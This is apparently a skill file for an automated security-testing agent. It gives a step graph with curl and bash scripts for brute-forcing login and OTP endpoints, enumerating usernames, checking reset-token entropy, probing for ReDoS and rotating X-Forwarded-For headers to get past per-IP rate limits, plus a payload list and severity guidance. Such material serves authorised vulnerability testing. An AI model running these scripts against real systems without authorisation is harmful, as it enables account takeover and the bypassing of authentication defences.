---
name: hunt-brute-force
description: "Hunt Missing/Weak Rate Limiting — login brute force, OTP/2FA brute force (10^6 keyspace), password-reset-token brute, credential stuffing, username/email enumeration via error-string / status-code / timing differences, weak password policy, missing CAPTCHA (CAPTCHA token replay / single-use / concurrency-window bypass specifics → hunt-captcha-bypass), IP-based rate-limit bypass via X-Forwarded-For and friends, ReDoS. Distinguishes hard lockout vs soft IP-throttle vs CAPTCHA-injection vs silent shadow-throttle (avoids false-negative 'no rate limit' conclusions). Medium to Critical depending on what the brute reaches (OTP→ATO = Critical)."
sources: public_research
report_count: 6
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "login/OTP/verify endpoints without effective rate limiting"
  - "weak password policy (short/no complexity)"
  - "password-reset token endpoint missing limit or using predictable tokens"
  - "enumeration signals: distinct error messages for valid vs invalid credentials"
  - "IP-based bypass signals: X-Forwarded-For, X-Real-IP, etc. headers accepted"
  - "ReDoS susceptible patterns: catastrophic backtracking regex in search/input fields"
requires:
  - "target exposes login, OTP verification, or password-reset endpoints"
  - "ability to capture a valid session cookie for OTP brute testing"
  - "access to test account with known credentials for baseline"
skip_if:
  - "target is API-only with no login/OTP/reset endpoints"
  - "all sensitive endpoints implement hard lockout or CAPTCHA gate"
  - "SameSite=Strict cookies and framebusting prevent brute (irrelevant to rate limit)"
related_skills:
  hunt-captcha-bypass: "CAPTCHA often the only rate-limit gate; bypass unlocks brute force"
  hunt-ato: "OTP brute, password-reset brute, credential stuffing all lead to ATO"
  hunt-forgot-password: "password-reset token brute chains to ATO"

## GRAPH

### 1. DETECT_RATE_LIMIT
type: probe
action: "Burst login attempts to detect any rate-limiting signals"
run: |
  for i in $(seq 1 50); do
    curl -s -o /tmp/bf_resp -w "%{http_code} %{time_total} %{size_download}\n" \
      -X POST "https://$TARGET/api/login" \
      -H "Content-Type: application/json" \
      -H "Cookie: $SESSION_COOKIE" \
      -d "{\"email\":\"test@$TARGET\",\"password\":\"wrong$i\"}"
    echo "$(cat /tmp/bf_resp)" >> /tmp/bf_log.txt
    sleep 0.1
  done
pass: "Rate limit signals (429, latency increase, body change) detected" → 2. CLASSIFY_RL
fail: "All 200/401 with stable latency/body" → 3. EXPLOIT_PROOF
note: "Detects any form of rate limiting, not just 429"

### 2. CLASSIFY_RL
type: detect
action: "Determine lock-out vs throttle vs captcha vs shadow"
run: |
  # Try correct credentials after burst
  curl -s -o /tmp/bf_correct -w "%{http_code}\n" \
    -X POST "https://$TARGET/api/login" \
    -H "Content-Type: application/json" \
    -H "Cookie: $SESSION_COOKIE" \
    -d "{\"email\":\"test@$TARGET\",\"password\":\"correct_password\"}"
  if grep -i "locked\|disabled\|account" /tmp/bf_correct; then
    echo "HARD_LOCKOUT"
  else
    echo "SOFT_THROTTLE_OR_CAPTCHA"
  fi
pass: "HARD_LOCKOUT" → 7. NOT_VULNERABLE
fail: "SOFT_THROTTLE_OR_CAPTCHA" → 4. IP_BYPASS_TEST
note: "Hard lockout is not exploitable; soft throttle may be bypassable"

### 3. EXPLOIT_PROOF
type: probe
action: "OTP brute PoC, enumeration, token entropy, ReDoS detection"
run: |
  # OTP brute PoC (101 codes)
  for CODE in $(seq -f "%06g" 0 100); do
    curl -s -o /dev/null -w "%{http_code}" \
      -X POST "https://$TARGET/api/verify-otp" \
      -H "Content-Type: application/json" \
      -H "Cookie: $SESSION_COOKIE" \
      -d "{\"otp\":\"$CODE\"}"
  done > /tmp/otp_resp.txt

  # Enumeration test
  curl -s -X POST "https://$TARGET/api/login" -H "Content-Type: application/json" \
    -H "Cookie: $SESSION_COOKIE" \
    -d "{\"email\":\"valid_user@$TARGET\",\"password\":\"wrong\"}" -o /tmp/valid
  curl -s -X POST "https://$TARGET/api/login" -H "Content-Type: application/json" \
    -H "Cookie: $SESSION_COOKIE" \
    -d "{\"email\":\"invalid_user@$TARGET\",\"password\":\"wrong\"}" -o /tmp/invalid
  if [ "$(cat /tmp/valid | awk '{print $1}')" != "$(cat /tmp/invalid | awk '{print $1}')" ]; then
    echo "ENUM_FOUND"
  else
    echo "ENUM_NOT_FOUND"
  fi

  # Token entropy (sample)
  python3 -c "
import sys, math, collections
if open('tokens.txt').read():
    c = collections.Counter(open('tokens.txt').read())
    n = len(open('tokens.txt').read())
    entropy = -sum(v/n*math.log2(v/n) for v in c.values())
    print('ENTROPY', entropy)
"
  # ReDoS detection (latency growth)
  for LEN in 5 10 15 20; do
    INPUT=$(python3 -c "print('a'*$LEN + '!')")
    T=$(curl -s -o /dev/null -w "%{time_total}" "https://$TARGET/search?q=$INPUT")
    echo "len=$LEN time=${T}s"
  done

  # Combine results
  if echo "$ENUM_FOUND$ENTROPY" | grep -q .; then
    echo "EVIDENCE_FOUND"
  else
    echo "EVIDENCE_NOT_FOUND"
  fi
pass: "EVIDENCE_FOUND" → 6. WRITE_FINDING
fail: "EVIDENCE_NOT_FOUND" → 7. NOT_VULNERABLE
note: "Proof of exploitability for reporting"

### 4. IP_BYPASS_TEST
type: probe
action: "Rotate X-Forwarded-For header to bypass per-IP rate limit"
run: |
  HEADERS=( "X-Forwarded-For" "X-Real-IP" "X-Originating-IP" "X-Client-IP" )
  for i in $(seq 1 60); do
    RAND_IP="$(shuf -i 1-254 -n1).$(shuf -i 1-254 -n1).$(shuf -i 1-254 -n1).$(shuf -i 1-254 -n1)"
    curl -s -o /dev/null -w "%{http_code}" \
      -X POST "https://$TARGET/api/login" \
      -H "Content-Type: application/json" \
      -H "Cookie: $SESSION_COOKIE" \
      -H "X-Forwarded-For: $RAND_IP" \
      -d "{\"email\":\"test@$TARGET\",\"password\":\"wrong$i\"}"
    sleep 0.1
  done
pass: "429 disappears with rotation, returns when disabled" → 5. EXPLOIT_PROOF_BYPASS
fail: "No change with rotation" → 7. NOT_VULNERABLE
note: "Combine with other findings for higher severity"

### 5. EXPLOIT_PROOF_BYPASS
type: probe
action: "Same exploit proof with IP rotation header"
run: |
  for CODE in $(seq -f "%06g" 0 100); do
    curl -s -o /dev/null -w "%{http_code}" \
      -X POST "https://$TARGET/api/verify-otp" \
      -H "Content-Type: application/json" \
      -H "Cookie: $SESSION_COOKIE" \
      -H "X-Forwarded-For: $(shuf -i 1-254 -n1).$(shuf -i 1-254 -n1).$(shuf -i 1-254 -n1).$(shuf -i 1-254 -n1)" \
      -d "{\"otp\":\"$CODE\"}"
  done
pass: "OTP brute works with bypass" → 6. WRITE_FINDING
fail: "OTP brute still blocked" → 7. NOT_VULNERABLE
note: "Exploit proof after IP bypass"

### 6. WRITE_FINDING
type: report
severity: High
title: "Missing/Weak Rate Limiting — brute force feasible on $ENDPOINT"
evidence:
  - "Burst login log showing rate limit bypass or absence"
  - "OTP brute PoC (101 consecutive attempts without lockout)"
  - "Enumeration difference in status code or response body"
  - "IP rotation test demonstrating bypass of per-IP limit"
note: "Severity: Critical if OTP/2FA or reset token brute leads to ATO; High for login credential stuffing"

### 7. NOT_VULNERABLE
type: report
severity: none
action: "Rate limiting properly enforced (hard lockout, soft throttle, CAPTCHA, or shadow throttle confirmed). Record and move on."

## PAYLOADS

- login burst payload: `{"email":"test@$TARGET","password":"wrong$i"}`
- OTP brute payload: `{"otp":"$CODE"}`
- enumeration payloads: `{"email":"valid_user@$TARGET","password":"wrong"}` and `{"email":"invalid_user@$TARGET","password":"wrong"}`
- IP rotation header: `X-Forwarded-For: $RAND_IP`
- token collection payload: `POST /forgot-password` with email parameter
- ReDoS payload: `GET /search?q=<a{20}!>` and similar lengths

## VALIDATION

Before reporting, confirm ALL three:
1. The endpoint shows consistent response differences under burst load (status, latency, or body) indicating a rate-limit state
2. A realistic attack path exists (OTP brute → ATO, credential stuffing → account takeover, or IP bypass enables targeted attacks)
3. Evidence demonstrates the attack works in practice (OTP brute PoC, enumeration difference, or IP bypass test)

False positives:
- All 200/401 with identical responses = no rate limit (verify with seed test)
- Hard lockout after N attempts = not exploitable (but lockout itself can be DoS finding)
- CAPTCHA after N attempts = may still be bypassable via hunt-captcha-bypass

## CHAINS

| Finding | Chain to | Combined impact |
|---|---|---|
| Missing OTP rate limit | hunt-ato | Critical ATO via MFA bypass |
| No login rate limit + enumeration | hunt-credential-stuffing | High severity credential spraying |
| IP-based rate limit bypass | hunt-brute-force | High severity bypass of all per-IP limits |
| Predictable reset token + no rate limit | hunt-ato | Critical ATO via account recovery |
| ReDoS on public field | (none) | Medium-High DoS impact |

## REFERENCES

- OWASP Authentication Testing Guide (AT-001) — rate limiting detection
- OWASP CAPTCHA Cheat Sheet — bypass patterns
- "Shadow Throttle" detection methodology — derived from industry reports
- Laxman Muthiyah Instagram OTP race/rotation research (2019–2021) — technique reference for password-reset brute